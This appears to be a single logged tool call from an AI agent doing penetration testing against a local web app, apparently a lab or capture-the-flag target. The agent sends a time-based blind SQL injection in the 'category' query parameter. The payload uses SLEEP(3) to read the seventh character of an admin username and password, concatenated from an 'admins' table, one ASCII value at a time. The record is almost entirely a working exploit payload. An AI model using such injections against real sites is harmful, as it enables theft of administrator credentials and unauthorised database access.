# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分确定第7字符ASCII值(范围103-106，测试=105)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII=105(i), 否则需区分103/104/106","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),7,1))=105,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分确定第7字符ASCII值(范围103-106，测试=105)","identifier":"sqli_time_blind_char7_narrow","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

